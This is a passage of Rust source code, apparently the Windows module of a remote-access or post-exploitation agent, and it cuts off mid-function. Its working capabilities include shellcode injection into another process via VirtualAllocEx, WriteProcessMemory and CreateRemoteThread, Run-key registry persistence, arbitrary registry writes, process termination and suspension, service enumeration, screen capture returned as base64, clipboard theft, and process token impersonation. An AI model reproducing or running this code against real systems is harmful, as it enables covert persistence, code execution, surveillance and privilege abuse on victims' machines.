        fn CreateCompatibleDC(hdc: isize) -> isize;
        fn CreateDIBSection(hdc: isize, bmi: *const BitmapInfoHeader, usage: u32, bits: *mut *mut c_void, section: isize, offset: u32) -> isize;
        fn SelectObject(hdc: isize, obj: isize) -> isize;
        fn BitBlt(hdc: isize, x: i32, y: i32, w: i32, h: i32, src: isize, sx: i32, sy: i32, rop: u32) -> i32;
        fn DeleteObject(obj: isize) -> i32;
        fn DeleteDC(hdc: isize) -> i32;
    }

    struct HandleGuard(Handle);
    impl Drop for HandleGuard {
        fn drop(&mut self) {
            if self.0 != 0 && self.0 != -1 {
                unsafe {
                    CloseHandle(self.0);
                }
            }
        }
    }

    struct RegKeyGuard(Hkey);
    impl Drop for RegKeyGuard {
        fn drop(&mut self) {
            if self.0 != 0 {
                unsafe {
                    RegCloseKey(self.0);
                }
            }
        }
    }

    fn wide(s: &str) -> Vec<u16> {
        s.encode_utf16().chain(std::iter::once(0)).collect()
    }

    fn from_utf16_buf(buf: &[u16]) -> String {
        let end = buf.iter().position(|c| *c == 0).unwrap_or(buf.len());
        String::from_utf16_lossy(&buf[..end])
    }

    fn last_os_err_code() -> i32 {
        std::io::Error::last_os_error().raw_os_error().unwrap_or(-1)
    }

    fn last_os_err_msg() -> String {
        std::io::Error::last_os_error().to_string()
    }

    fn starts_with_ignore_ascii_case(s: &str, prefix: &str) -> bool {
        let sb = s.as_bytes();
        let pb = prefix.as_bytes();
        sb.len() >= pb.len() && sb[..pb.len()].eq_ignore_ascii_case(pb)
    }

    unsafe fn token_info(token: Handle, class: u32) -> Option<Vec<u8>> {
        let mut needed: u32 = 0;
        GetTokenInformation(token, class, std::ptr::null_mut(), 0, &mut needed);
        if needed == 0 {
            return None;
        }
        let mut buf = vec![0u8; needed as usize];
        if GetTokenInformation(token, class, buf.as_mut_ptr(), needed, &mut needed) == 0 {
            return None;
        }
        Some(buf)
    }

    unsafe fn sid_to_string(sid: *const u8) -> String {
        if sid.is_null() {
            return String::new();
        }
        let revision = *sid;
        let count = *sid.add(1) as usize;
        let mut authority: u64 = 0;
        for i in 0..6 {
            authority = (authority << 8) | *sid.add(2 + i) as u64;
        }
        let mut s = format!("S-{revision}-{authority}");
        for i in 0..count {
            let base = sid.add(8 + i * 4);
            let mut b = [0u8; 4];
            b.copy_from_slice(std::slice::from_raw_parts(base, 4));
            s.push_str(&format!("-{}", u32::from_le_bytes(b)));
        }
        s
    }

    unsafe fn lookup_account(sid: *const u8) -> Option<(String, String)> {
        if sid.is_null() {
            return None;
        }
        let mut name = vec![0u16; 257];
        let mut domain = vec![0u16; 257];
        let mut name_len = name.len() as u32;
        let mut domain_len = domain.len() as u32;
        let mut sid_type: u32 = 0;
        let ok = LookupAccountSidW(
            std::ptr::null(),
            sid,
            name.as_mut_ptr(),
            &mut name_len,
            domain.as_mut_ptr(),
            &mut domain_len,
            &mut sid_type,
        );
        if ok == 0 {
            return None;
        }
        Some((
            from_utf16_buf(&name[..(name_len as usize).min(name.len())]),
            from_utf16_buf(&domain[..(domain_len as usize).min(domain.len())]),
        ))
    }

    unsafe fn token_user(token: Handle) -> (String, Option<(String, String)>) {
        let Some(buf) = token_info(token, 1) else {
            return (String::new(), None);
        };
        if buf.len() < std::mem::size_of::<usize>() {
            return (String::new(), None);
        }
        let sid = std::ptr::read_unaligned(buf.as_ptr() as *const *const u8);
        (sid_to_string(sid), lookup_account(sid))
    }

    unsafe fn token_bool(token: Handle, class: u32) -> bool {
        match token_info(token, class) {
            Some(buf) if buf.len() >= 4 => u32::from_le_bytes([buf[0], buf[1], buf[2], buf[3]]) != 0,
            _ => false,
        }
    }

    unsafe fn token_privileges(token: Handle) -> (Vec<String>, Vec<String>) {
        let Some(buf) = token_info(token, 3) else {
            return (Vec::new(), Vec::new());
        };
        if buf.len() < 4 {
            return (Vec::new(), Vec::new());
        }
        let count = u32::from_le_bytes([buf[0], buf[1], buf[2], buf[3]]) as usize;
        let mut all = Vec::new();
        let mut enabled = Vec::new();
        for i in 0..count {
            let off = 4 + i * 12;
            if off + 12 > buf.len() {
                break;
            }
            let low = u32::from_le_bytes([buf[off], buf[off + 1], buf[off + 2], buf[off + 3]]);
            let high = i32::from_le_bytes([buf[off + 4], buf[off + 5], buf[off + 6], buf[off + 7]]);
            let attrs = u32::from_le_bytes([buf[off + 8], buf[off + 9], buf[off + 10], buf[off + 11]]);
            let luid = Luid { low, high };
            let mut name_buf = vec![0u16; 256];
            let mut size = name_buf.len() as u32;
            let r = LookupPrivilegeNameW(std::ptr::null(), &luid, name_buf.as_mut_ptr(), &mut size);
            if r == 0 || size == 0 {
                continue;
            }
            let name = from_utf16_buf(&name_buf[..(size as usize).min(name_buf.len())]);
            if name.is_empty() {
                continue;
            }
            all.push(name.clone());
            if attrs & 0x0000_0002 != 0 {
                enabled.push(name);
            }
        }
        all.sort();
        enabled.sort();
        (all, enabled)
    }

    pub(super) fn token_enum_platform() -> Result<CapResult, CapError> {
        let mut tok: Handle = 0;
        let ok = unsafe { OpenProcessToken(GetCurrentProcess() as Handle, 0x0008, &mut tok) };
        if ok == 0 {
            return Err(CapError::internal(format!(
                "token_enum: OpenProcessToken: {}",
                last_os_err_msg()
            )));
        }
        let _tok = HandleGuard(tok);
        let elevated = unsafe { token_bool(tok, 20) };
        let restricted = unsafe { token_bool(tok, 21) };
        let (user_sid, account) = unsafe { token_user(tok) };
        let group_count = unsafe {
            match token_info(tok, 2) {
                Some(buf) if buf.len() >= 4 => {
                    u32::from_le_bytes([buf[0], buf[1], buf[2], buf[3]]) as usize
                }
                _ => 0,
            }
        };
        let (privs, enabled) = unsafe { token_privileges(tok) };
        let mut out = json!({
            "supported": true,
            "os": "windows",
            "elevated": elevated,
            "user_sid": user_sid,
            "restricted": restricted,
            "group_count": group_count,
            "privilege_count": privs.len(),
            "privileges": privs,
            "enabled_privileges": enabled,
        });
        if let Some((acc, dom)) = account {
            out["account"] = json!(acc);
            out["domain"] = json!(dom);
        }
        Ok(struct_result(out))
    }

    fn split_registry_path(raw: &str) -> Result<(Hkey, String, &'static str), CapError> {
        let trimmed = raw.trim();
        let (root, offset, hive_name): (Hkey, usize, &'static str) = if starts_with_ignore_ascii_case(trimmed, "HKLM\\") {
            (HKLM, 5, "HKLM")
        } else if starts_with_ignore_ascii_case(trimmed, "HKCU\\") {
            (HKCU, 5, "HKCU")
        } else if starts_with_ignore_ascii_case(trimmed, "HKEY_LOCAL_MACHINE\\") {
            (HKLM, 19, "HKLM")
        } else if starts_with_ignore_ascii_case(trimmed, "HKEY_CURRENT_USER\\") {
            (HKCU, 18, "HKCU")
        } else {
            return Err(CapError::invalid(
                "run_key path must start with HKLM\\ or HKCU\\",
            ));
        };
        let rest = trimmed[offset..].trim_start_matches('\\');
        if rest.is_empty() {
            return Err(CapError::invalid("run_key path is missing a subkey"));
        }
        Ok((root, rest.to_string(), hive_name))
    }

    pub(super) fn persist_registry_set(name: &str, path: &str, command: &str) -> Result<Value, CapError> {
        let (root, subkey, hive_name) = split_registry_path(path)?;
        let sub_w = wide(&subkey);
        let name_w = wide(name);
        let mut hkey: Hkey = 0;
        let r = unsafe {
            RegCreateKeyExW(
                root,
                sub_w.as_ptr(),
                0,
                std::ptr::null(),
                0,
                0x0002 | 0x0001,
                std::ptr::null(),
                &mut hkey,
                std::ptr::null_mut(),
            )
        };
        if r != 0 {
            return Err(CapError::internal(format!(
                "persist_install: CreateKey: error {r}"
            )));
        }
        let _g = RegKeyGuard(hkey);
        let val_w: Vec<u16> = command.encode_utf16().collect();
        let mut bytes = Vec::with_capacity((val_w.len() + 1) * 2);
        for u in &val_w {
            bytes.extend_from_slice(&u.to_le_bytes());
        }
        bytes.extend_from_slice(&[0, 0]);
        let r = unsafe {
            RegSetValueExW(hkey, name_w.as_ptr(), 0, 1, bytes.as_ptr(), bytes.len() as u32)
        };
        if r != 0 {
            return Err(CapError::internal(format!(
                "persist_install: SetStringValue: error {r}"
            )));
        }
        Ok(json!({"hive": hive_name, "subkey": subkey}))
    }

    pub(super) fn persist_registry_delete(name: &str, path: &str) -> Result<Value, CapError> {
        let (root, subkey, hive_name) = split_registry_path(path)?;
        let sub_w = wide(&subkey);
        let name_w = wide(name);
        let mut hkey: Hkey = 0;
        let r = unsafe { RegOpenKeyExW(root, sub_w.as_ptr(), 0, 0x0002 | 0x0001, &mut hkey) };
        if r == 2 {
            return Ok(json!({"hive": hive_name, "subkey": subkey, "existed": false, "removed": false}));
        }
        if r != 0 {
            return Err(CapError::internal(format!(
                "persist_remove: OpenKey: error {r}"
            )));
        }
        let _g = RegKeyGuard(hkey);
        let q = unsafe {
            RegQueryValueExW(
                hkey,
                name_w.as_ptr(),
                std::ptr::null_mut(),
                std::ptr::null_mut(),
                std::ptr::null_mut(),
                std::ptr::null_mut(),
            )
        };
        let existed = q == 0;
        let d = unsafe { RegDeleteValueW(hkey, name_w.as_ptr()) };
        if d != 0 && d != 2 {
            return Err(CapError::internal(format!(
                "persist_remove: DeleteValue: error {d}"
            )));
        }
        let q2 = unsafe {
            RegQueryValueExW(
                hkey,
                name_w.as_ptr(),
                std::ptr::null_mut(),
                std::ptr::null_mut(),
                std::ptr::null_mut(),
                std::ptr::null_mut(),
            )
        };
        let verified_absent = q2 != 0;
        Ok(json!({
            "hive": hive_name,
            "subkey": subkey,
            "existed": existed,
            "removed": existed && verified_absent,
        }))
    }

    pub(super) fn inject_platform(pid: u32, shellcode: Vec<u8>, timeout_ms: u64) -> Result<CapResult, CapError> {
        const PROCESS_ACCESS: u32 = 0x0002 | 0x0008 | 0x0010 | 0x0020 | 0x0400;
        let proc_h = unsafe { OpenProcess(PROCESS_ACCESS, 0, pid) };
        if proc_h == 0 {
            return Err(CapError::internal(format!(
                "inject: OpenProcess({pid}): {}",
                last_os_err_msg()
            )));
        }
        let _pg = HandleGuard(proc_h);
        let size = shellcode.len();
        let addr = unsafe { VirtualAllocEx(proc_h, std::ptr::null_mut(), size, 0x3000, 0x04) };
        if addr.is_null() {
            return Err(CapError::internal(format!(
                "inject: VirtualAllocEx failed: {}",
                last_os_err_msg()
            )));
        }
        struct FreeGuard {
            proc_h: Handle,
            addr: *mut c_void,
            armed: bool,
        }
        impl Drop for FreeGuard {
            fn drop(&mut self) {
                if self.armed {
                    unsafe {
                        VirtualFreeEx(self.proc_h, self.addr, 0, 0x8000);
                    }
                }
            }
        }
        let mut free_guard = FreeGuard { proc_h, addr, armed: true };
        let mut written: usize = 0;
        let ok = unsafe { WriteProcessMemory(proc_h, addr, shellcode.as_ptr(), size, &mut written) };
        if ok == 0 {
            return Err(CapError::internal(format!(
                "inject: WriteProcessMemory: {}",
                last_os_err_msg()
            )));
        }
        if written != size {
            return Err(CapError::internal(format!(
                "inject: short write {written}/{size}"
            )));
        }
        let mut old_protect: u32 = 0;
        let ok = unsafe { VirtualProtectEx(proc_h, addr, size, 0x20, &mut old_protect) };
        if ok == 0 {
            return Err(CapError::internal(format!(
                "inject: VirtualProtectEx: {}",
                last_os_err_msg()
            )));
        }
        let mut tid: u32 = 0;
        let thread_h = unsafe {
            CreateRemoteThread(proc_h, std::ptr::null(), 0, addr, std::ptr::null_mut(), 0, &mut tid)
        };
        if thread_h == 0 {
            return Err(CapError::internal(format!(
                "inject: CreateRemoteThread failed: {}",
                last_os_err_msg()
            )));
        }
        let _tg = HandleGuard(thread_h);
        let deadline = Instant::now() + Duration::from_millis(timeout_ms);
        loop {
            let remaining = deadline.saturating_duration_since(Instant::now());
            if remaining.is_zero() {
                return Err(CapError::internal(format!(
                    "inject: timed out waiting for remote thread in pid {pid}"
                )));
            }
            let slice = if remaining.as_millis() < 20 { 1 } else { 20 };
            let ev = unsafe { WaitForSingleObject(thread_h, slice) };
            if ev == 0 {
                break;
            }
            if ev == 0x102 {
                continue;
            }
            return Err(CapError::internal(format!(
                "inject: unexpected wait result {ev:#x}"
            )));
        }
        let mut exit_code: u32 = 0;
        let ok = unsafe { GetExitCodeThread(thread_h, &mut exit_code) };
        if ok == 0 {
            return Err(CapError::internal(format!(
                "inject: GetExitCodeThread failed: {}",
                last_os_err_msg()
            )));
        }
        free_guard.armed = false;
        unsafe {
            VirtualFreeEx(proc_h, addr, 0, 0x8000);
        }
        Ok(struct_result(json!({
            "supported": true,
            "os": "windows",
            "pid": pid,
            "thread_id": tid,
            "exit_code": exit_code,
            "shellcode_bytes": size,
            "bytes_written": written,
            "allocated": true,
            "executed": true,
        })))
    }

    pub(super) fn process_control_platform(pid: u32, action: &str) -> Result<CapResult, CapError> {
        match action {
            "kill" | "force_kill" => {
                let h = unsafe { OpenProcess(0x0001, 0, pid) };
                if h == 0 {
                    return Err(CapError::internal(format!(
                        "process_control: OpenProcess({pid}): {}",
                        last_os_err_msg()
                    )));
                }
                let _g = HandleGuard(h);
                let ok = unsafe { TerminateProcess(h, 1) };
                if ok == 0 {
                    return Err(CapError::internal(format!(
                        "process_control: TerminateProcess({pid}): {}",
                        last_os_err_msg()
                    )));
                }
                Ok(struct_result(json!({
                    "supported": true, "os": "windows", "pid": pid, "action": action, "terminated": true,
                })))
            }
            "suspend" | "resume" => {
                let h = unsafe { OpenProcess(0x0800, 0, pid) };
                if h == 0 {
                    return Err(CapError::internal(format!(
                        "process_control: OpenProcess({pid}): {}",
                        last_os_err_msg()
                    )));
                }
                let _g = HandleGuard(h);
                let status = unsafe {
                    if action == "suspend" {
                        NtSuspendProcess(h)
                    } else {
                        NtResumeProcess(h)
                    }
                };
                if status != 0 {
                    return Err(CapError::internal(format!(
                        "process_control: {action}({pid}) status=0x{:x}",
                        status as u32
                    )));
                }
                let mut out = json!({
                    "supported": true, "os": "windows", "pid": pid, "action": action,
                });
                if action == "suspend" {
                    out["suspended"] = json!(true);
                } else {
                    out["resumed"] = json!(true);
                }
                Ok(struct_result(out))
            }
            other => Err(CapError::invalid(format!(
                "unsupported process action {other:?}"
            ))),
        }
    }

    fn service_state_name(st: u32) -> String {
        match st {
            1 => "stopped",
            2 => "start_pending",
            3 => "stop_pending",
            4 => "running",
            5 => "continue_pending",
            6 => "pause_pending",
            7 => "paused",
            other => return format!("state_{other}"),
        }
        .to_string()
    }

    pub(super) fn service_enum_platform() -> Result<CapResult, CapError> {
        let scm = unsafe { OpenSCManagerW(std::ptr::null(), std::ptr::null(), 0x0001 | 0x0004) };
        if scm == 0 {
            return Err(CapError::internal(format!(
                "service_enum: OpenSCManager: {}",
                last_os_err_msg()
            )));
        }
        struct ScmGuard(isize);
        impl Drop for ScmGuard {
            fn drop(&mut self) {
                unsafe {
                    CloseServiceHandle(self.0);
                }
            }
        }
        let _g = ScmGuard(scm);
        let mut buf: Vec<u8> = Vec::new();
        let mut needed: u32 = 0;
        let mut returned: u32 = 0;
        loop {
            let ptr = if buf.is_empty() {
                std::ptr::null_mut()
            } else {
                buf.as_mut_ptr()
            };
            let r = unsafe {
                EnumServicesStatusExW(
                    scm,
                    0,
                    0x30,
                    0x3,
                    ptr,
                    buf.len() as u32,
                    &mut needed,
                    &mut returned,
                    std::ptr::null_mut(),
                    std::ptr::null(),
                )
            };
            if r != 0 {
                break;
            }
            let err = last_os_err_code();
            if err != 234 || needed as usize <= buf.len() || needed > 8 << 20 {
                return Err(CapError::internal(format!(
                    "service_enum: EnumServicesStatusEx: error {err}"
                )));
            }
            buf = vec![0u8; needed as usize];
        }
        let mut entries: Vec<(String, String)> = Vec::new();
        if returned > 0 && !buf.is_empty() {
            for i in 0..returned as usize {
                let off = i * 56;
                if off + 24 > buf.len() {
                    break;
                }
                let name_ptr =
                    usize::from_le_bytes(buf[off..off + 8].try_into().unwrap()) as *const u16;
                if name_ptr.is_null() {
                    continue;
                }
                let name = unsafe {
                    let mut len = 0usize;
                    while len < 4096 && *name_ptr.add(len) != 0 {
                        len += 1;
                    }
                    String::from_utf16_lossy(std::slice::from_raw_parts(name_ptr, len))
                };
                if name.is_empty() {
                    continue;
                }
                let state = u32::from_le_bytes(buf[off + 20..off + 24].try_into().unwrap());
                entries.push((name, service_state_name(state)));
            }
        }
        entries.sort_by(|a, b| a.0.cmp(&b.0));
        entries.truncate(256);
        let services: Vec<Value> = entries
            .iter()
            .map(|(n, s)| json!({"name": n, "state": s}))
            .collect();
        Ok(struct_result(json!({
            "supported": true, "os": "windows", "services": services, "count": services.len(),
        })))
    }

    fn reg_root(hive: &str) -> (Hkey, &'static str) {
        match hive {
            "HKLM" => (HKLM, "HKLM"),
            _ => (HKCU, "HKCU"),
        }
    }

    pub(super) fn registry_write_platform(
        hive: &str,
        reg_path: &str,
        name: &str,
        value_type: &str,
        value: &str,
    ) -> Result<CapResult, CapError> {
        let (root, hive_name) = reg_root(hive);
        let subkey = reg_path.trim_start_matches('\\').to_string();
        let sub_w = wide(&subkey);
        let name_w = wide(name);
        let mut existed_before = false;
        let mut rk: Hkey = 0;
        if unsafe { RegOpenKeyExW(root, sub_w.as_ptr(), 0, 0x0001, &mut rk) } == 0 {
            let q = unsafe {
                RegQueryValueExW(
                    rk,
                    name_w.as_ptr(),
                    std::ptr::null_mut(),
                    std::ptr::null_mut(),
                    std::ptr::null_mut(),
                    std::ptr::null_mut(),
                )
            };
            existed_before = q == 0;
            unsafe {
                RegCloseKey(rk);
            }
        }
        let mut hkey: Hkey = 0;
        let r = unsafe {
            RegCreateKeyExW(
                root,
                sub_w.as_ptr(),
                0,
                std::ptr::null(),
                0,
                0x0002 | 0x0001,
                std::ptr::null(),
                &mut hkey,
                std::ptr::null_mut(),
            )
        };
        if r != 0 {
            return Err(CapError::internal(format!(
                "registry_write: CreateKey: error {r}"
            )));
        }
        let _g = RegKeyGuard(hkey);
        let (reg_type, data): (u32, Vec<u8>) = match value_type {
            "string" | "expand_string" => {
                let ty = if value_type == "string" { 1 } else { 2 };
                let w: Vec<u16> = value.encode_utf16().collect();
                let mut b = Vec::with_capacity((w.len() + 1) * 2);
                for u in &w {
                    b.extend_from_slice(&u.to_le_bytes());
                }
                b.extend_from_slice(&[0, 0]);
                (ty, b)
            }
            "dword" => {
                let n = parse_uint_go_base0(value, 32)
                    .ok_or_else(|| CapError::invalid("dword value must parse as uint32"))?;
                (4, (n as u32).to_le_bytes().to_vec())
            }
            "qword" => {
                let n = parse_uint_go_base0(value, 64)
                    .ok_or_else(|| CapError::invalid("qword value must parse as uint64"))?;
                (11, n.to_le_bytes().to_vec())
            }
            other => {
                return Err(CapError::invalid(format!(
                    "unsupported value_type {other:?}"
                )))
            }
        };
        let r = unsafe {
            RegSetValueExW(hkey, name_w.as_ptr(), 0, reg_type, data.as_ptr(), data.len() as u32)
        };
        if r != 0 {
            return Err(CapError::internal(format!(
                "registry_write: set value: error {r}"
            )));
        }
        let mut verified = false;
        let mut vk: Hkey = 0;
        if unsafe { RegOpenKeyExW(root, sub_w.as_ptr(), 0, 0x0001, &mut vk) } == 0 {
            let q = unsafe {
                RegQueryValueExW(
                    vk,
                    name_w.as_ptr(),
                    std::ptr::null_mut(),
                    std::ptr::null_mut(),
                    std::ptr::null_mut(),
                    std::ptr::null_mut(),
                )
            };
            verified = q == 0;
            unsafe {
                RegCloseKey(vk);
            }
        }
        Ok(struct_result(json!({
            "supported": true,
            "os": "windows",
            "hive": hive_name,
            "path": subkey,
            "name": name,
            "value_type": value_type,
            "value_bytes": value.len(),
            "existed_before": existed_before,
            "written": true,
            "verified": verified,
        })))
    }

    pub(super) fn registry_delete_platform(hive: &str, reg_path: &str, name: &str) -> Result<CapResult, CapError> {
        let (root, hive_name) = reg_root(hive);
        let subkey = reg_path.trim_start_matches('\\').to_string();
        let sub_w = wide(&subkey);
        let name_w = wide(name);
        let mut hkey: Hkey = 0;
        let r = unsafe { RegOpenKeyExW(root, sub_w.as_ptr(), 0, 0x0002 | 0x0001, &mut hkey) };
        if r == 2 {
            return Ok(struct_result(json!({
                "supported": true, "os": "windows", "hive": hive_name, "path": subkey, "name": name,
                "existed": false, "removed": false, "verified_absent": true,
            })));
        }
        if r != 0 {
            return Err(CapError::internal(format!(
                "registry_delete: OpenKey: error {r}"
            )));
        }
        let _g = RegKeyGuard(hkey);
        let q = unsafe {
            RegQueryValueExW(
                hkey,
                name_w.as_ptr(),
                std::ptr::null_mut(),
                std::ptr::null_mut(),
                std::ptr::null_mut(),
                std::ptr::null_mut(),
            )
        };
        let existed = q == 0;
        let d = unsafe { RegDeleteValueW(hkey, name_w.as_ptr()) };
        if d != 0 && d != 2 {
            return Err(CapError::internal(format!(
                "registry_delete: DeleteValue: error {d}"
            )));
        }
        let q2 = unsafe {
            RegQueryValueExW(
                hkey,
                name_w.as_ptr(),
                std::ptr::null_mut(),
                std::ptr::null_mut(),
                std::ptr::null_mut(),
                std::ptr::null_mut(),
            )
        };
        let verified_absent = q2 != 0;
        Ok(struct_result(json!({
            "supported": true,
            "os": "windows",
            "hive": hive_name,
            "path": subkey,
            "name": name,
            "existed": existed,
            "removed": existed && verified_absent,
            "verified_absent": verified_absent,
        })))
    }

    fn adler32(data: &[u8]) -> u32 {
        let mut a: u32 = 1;
        let mut b: u32 = 0;
        for &byte in data {
            a = (a + byte as u32) % 65521;
            b = (b + a) % 65521;
        }
        (b << 16) | a
    }

    fn png_chunk(out: &mut Vec<u8>, kind: &[u8; 4], data: &[u8]) {
        out.extend_from_slice(&(data.len() as u32).to_be_bytes());
        out.extend_from_slice(kind);
        out.extend_from_slice(data);
        let mut crc_in = Vec::with_capacity(4 + data.len());
        crc_in.extend_from_slice(kind);
        crc_in.extend_from_slice(data);
        out.extend_from_slice(&crate::blobout::crc32_ieee(&crc_in).to_be_bytes());
    }

    /// Minimal self-contained PNG encoder (RGBA8, filter None, zlib stored blocks).
    fn encode_png_rgba(width: usize, height: usize, pixels: &[u8]) -> Result<Vec<u8>, String> {
        let mut raw = Vec::with_capacity(height * (1 + width * 4));
        for y in 0..height {
            raw.push(0);
            let start = y * width * 4;
            raw.extend_from_slice(&pixels[start..start + width * 4]);
        }
        let mut z = Vec::with_capacity(raw.len() + 64);
        z.extend_from_slice(&[0x78, 0x01]);
        let mut off = 0usize;
        while off < raw.len() {
            let len = (raw.len() - off).min(65535);
            let last = off + len == raw.len();
            z.push(if last { 1 } else { 0 });
            z.extend_from_slice(&(len as u16).to_le_bytes());
            z.extend_from_slice(&(!(len as u16)).to_le_bytes());
            z.extend_from_slice(&raw[off..off + len]);
            off += len;
        }
        z.extend_from_slice(&adler32(&raw).to_be_bytes());
        let mut out = Vec::new();
        out.extend_from_slice(&[0x89, b'P', b'N', b'G', 0x0d, 0x0a, 0x1a, 0x0a]);
        let mut ihdr = Vec::new();
        ihdr.extend_from_slice(&(width as u32).to_be_bytes());
        ihdr.extend_from_slice(&(height as u32).to_be_bytes());
        ihdr.extend_from_slice(&[8, 6, 0, 0, 0]);
        png_chunk(&mut out, b"IHDR", &ihdr);
        png_chunk(&mut out, b"IDAT", &z);
        png_chunk(&mut out, b"IEND", &[]);
        Ok(out)
    }

    pub(super) fn screenshot_platform(max_w: i64, max_h: i64) -> Result<CapResult, CapError> {
        let w = unsafe { GetSystemMetrics(0) };
        let h = unsafe { GetSystemMetrics(1) };
        if w <= 0 || h <= 0 || w > 16384 || h > 16384 {
            return Err(CapError::internal(format!(
                "screenshot: invalid screen metrics {w}x{h}"
            )));
        }
        let hdc_screen = unsafe { GetDC(0) };
        if hdc_screen == 0 {
            return Err(CapError::internal("screenshot: GetDC failed"));
        }
        struct DcGuard(isize);
        impl Drop for DcGuard {
            fn drop(&mut self) {
                unsafe {
                    ReleaseDC(0, self.0);
                }
            }
        }
        let _dc = DcGuard(hdc_screen);
        let hdc_mem = unsafe { CreateCompatibleDC(hdc_screen) };
        if hdc_mem == 0 {
            return Err(CapError::internal("screenshot: CreateCompatibleDC failed"));
        }
        struct MemDcGuard(isize);
        impl Drop for MemDcGuard {
            fn drop(&mut self) {
                unsafe {
                    DeleteDC(self.0);
                }
            }
        }
        let _mem = MemDcGuard(hdc_mem);
        let bih = BitmapInfoHeader {
            size: std::mem::size_of::<BitmapInfoHeader>() as u32,
            width: w,
            height: -h,
            planes: 1,
            bit_count: 32,
            compression: 0,
            size_image: 0,
            x_pels: 0,
            y_pels: 0,
            clr_used: 0,
            clr_important: 0,
        };
        let mut bits: *mut c_void = std::ptr::null_mut();
        let hbm = unsafe { CreateDIBSection(hdc_screen, &bih, 0, &mut bits, 0, 0) };
        if hbm == 0 || bits.is_null() {
            return Err(CapError::internal("screenshot: CreateDIBSection failed"));
        }
        struct BmpGuard(isize);
        impl Drop for BmpGuard {
            fn drop(&mut self) {
                unsafe {
                    DeleteObject(self.0);
                }
            }
        }
        let _bmp = BmpGuard(hbm);
        let old = unsafe { SelectObject(hdc_mem, hbm) };
        let ok = unsafe { BitBlt(hdc_mem, 0, 0, w, h, hdc_screen, 0, 0, 0x00CC_0020) };
        if old != 0 {
            unsafe {
                SelectObject(hdc_mem, old);
            }
        }
        if ok == 0 {
            return Err(CapError::internal("screenshot: BitBlt failed"));
        }
        let src_w = w as usize;
        let src_h = h as usize;
        let total = src_w * src_h * 4;
        let mut buf = vec![0u8; total];
        unsafe {
            std::ptr::copy_nonoverlapping(bits as *const u8, buf.as_mut_ptr(), total);
        }
        let (mut dst_w, mut dst_h) = (src_w, src_h);
        if dst_w > max_w as usize || dst_h > max_h as usize {
            let scale = (max_w as f64 / src_w as f64).min(max_h as f64 / src_h as f64);
            dst_w = ((src_w as f64 * scale) as usize).max(1);
            dst_h = ((src_h as f64 * scale) as usize).max(1);
        }
        let mut rgba = vec![0u8; dst_w * dst_h * 4];
        for y in 0..dst_h {
            let sy = y * src_h / dst_h;
            for x in 0..dst_w {
                let sx = x * src_w / dst_w;
                let off = (sy * src_w + sx) * 4;
                let out_off = (y * dst_w + x) * 4;
                rgba[out_off] = buf[off + 2];
                rgba[out_off + 1] = buf[off + 1];
                rgba[out_off + 2] = buf[off];
                rgba[out_off + 3] = 255;
            }
        }
        let png = encode_png_rgba(dst_w, dst_h, &rgba)
            .map_err(|e| CapError::internal(format!("screenshot: encode png: {e}")))?;
        if png.len() > 8 << 20 {
            return Err(CapError::internal(format!(
                "screenshot: png too large ({} bytes)",
                png.len()
            )));
        }
        Ok(struct_result(json!({
            "supported": true,
            "os": "windows",
            "format": "png",
            "width": dst_w,
            "height": dst_h,
            "original_width": src_w,
            "original_height": src_h,
            "bytes": png.len(),
            "image_base64": base64::engine::general_purpose::STANDARD.encode(&png),
        })))
    }

    pub(super) fn clipboard_platform(action: &str, text: &str) -> Result<CapResult, CapError> {
        let mut opened = false;
        for _ in 0..8 {
            if unsafe { OpenClipboard(0) } != 0 {
                opened = true;
                break;
            }
            std::thread::sleep(Duration::from_millis(20));
        }
        if !opened {
            return Err(CapError::internal("clipboard: OpenClipboard failed"));
        }
        struct ClipGuard;
        impl Drop for ClipGuard {
            fn drop(&mut self) {
                unsafe {
                    CloseClipboard();
                }
            }
        }
        let _g = ClipGuard;
        match action {
            "get" => {
                let h = unsafe { GetClipboardData(13) };
                if h == 0 {
                    return Ok(struct_result(json!({
                        "supported": true, "os": "windows", "action": "get", "text": "", "length": 0,
                    })));
                }
                let ptr = unsafe { GlobalLock(h as *mut c_void) };
                if ptr.is_null() {
                    return Err(CapError::internal("clipboard: GlobalLock failed"));
                }
                let size = unsafe { GlobalSize(h as *mut c_void) }.min(131072);
                let units = (size / 2).min(32768);
                let mut out_text = String::new();
                if units > 0 {
                    let u16s = unsafe { std::slice::from_raw_parts(ptr as *const u16, units) };
                    let end = u16s.iter().position(|c| *c == 0).unwrap_or(units);
                    out_text = String::from_utf16_lossy(&u16s[..end]);
                }
                unsafe {
                    GlobalUnlock(h as *mut c_void);
                }
                Ok(struct_result(json!({
                    "supported": true, "os": "windows", "action": "get", "text": out_text,
                    "length": out_text.len(),
                })))
            }
            "set" => {
                let w: Vec<u16> = text.encode_utf16().chain(std::iter::once(0)).collect();
                unsafe {
                    EmptyClipboard();
                }
                let hmem = unsafe { GlobalAlloc(0x0002, w.len() * 2) };
                if hmem.is_null() {
                    return Err(CapError::internal("clipboard: GlobalAlloc failed"));
                }
                let ptr = unsafe { GlobalLock(hmem) };
                if ptr.is_null() {
                    unsafe {
                        GlobalFree(hmem);
                    }
                    return Err(CapError::internal("clipboard: GlobalLock failed"));
                }
                unsafe {
                    std::ptr::copy_nonoverlapping(w.as_ptr(), ptr as *mut u16, w.len());
                    GlobalUnlock(hmem);
                }
                let r = unsafe { SetClipboardData(13, hmem as isize) };
                if r == 0 {
                    unsafe {
                        GlobalFree(hmem);
                    }
                    return Err(CapError::internal("clipboard: SetClipboardData failed"));
                }
                Ok(struct_result(json!({
                    "supported": true, "os": "windows", "action": "set", "length": text.len(), "written": true,
                })))
            }
            other => Err(CapError::invalid(format!(
                "action must be get or set (got {other:?})"
            ))),
        }
    }

    pub(super) fn token_impersonate_platform(pid: u32, action: &str) -> Result<CapResult, CapError> {
        if action == "revert" {
            return Ok(struct_result(json!({
                "supported": true, "os": "windows", "action": "revert", "reverted": true, "active": false,
                "note": "impersonation is one-shot per call and is always reverted before returning",
            })));
        }
        let pid_u32 = pid;
        let joined = std::thread::spawn(move || -> Result<Value, String> {
            let proc_h = unsafe { OpenProcess(0x1000, 0, pid_u32) };
            if proc_h == 0 {
                return Err(format!(
                    "token_impersonate: OpenProcess({pid_u32}): {}",
                    last_os_err_msg()
                ));
            }
            let _pg = HandleGuard(proc_h);
            let mut src: Handle = 0;
            if unsafe { OpenProcessToken(proc_h, 0x0002 | 0x0008, &mut src) } == 0 {
                return Err(format!(
                    "token_impersonate: OpenProcessToken({pid_u32}): {}",
                    last_os_err_msg()
                ));
            }
            let _sg = HandleGuard(src);
            let mut dup: Handle = 0;
            if unsafe {
